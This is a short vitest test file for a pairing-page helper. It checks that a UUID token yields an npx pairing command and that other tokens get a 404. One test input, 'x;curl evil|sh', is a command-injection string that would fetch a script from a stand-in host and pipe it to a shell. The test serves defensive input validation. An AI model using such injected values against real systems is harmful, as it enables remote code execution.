import {describe, expect, test} from 'vitest'
import {pairResponse} from '../../src/lib/pair-text'
import {SITE} from '../../src/lib/site-urls'

describe('the pairing page', () => {
  test('a uuid token gets the pairing command, anything else gets 404 and no command', async () => {
    const token = crypto.randomUUID()
    const page = pairResponse(token, SITE)
    expect(page.status).toBe(200)
    expect(await page.text()).toContain(`npx @conciv/try --token ${token}\n`)

    const injected = pairResponse('x;curl evil|sh', SITE)
    expect(injected.status).toBe(404)
    expect(await injected.text()).not.toContain('curl evil')
  })
})
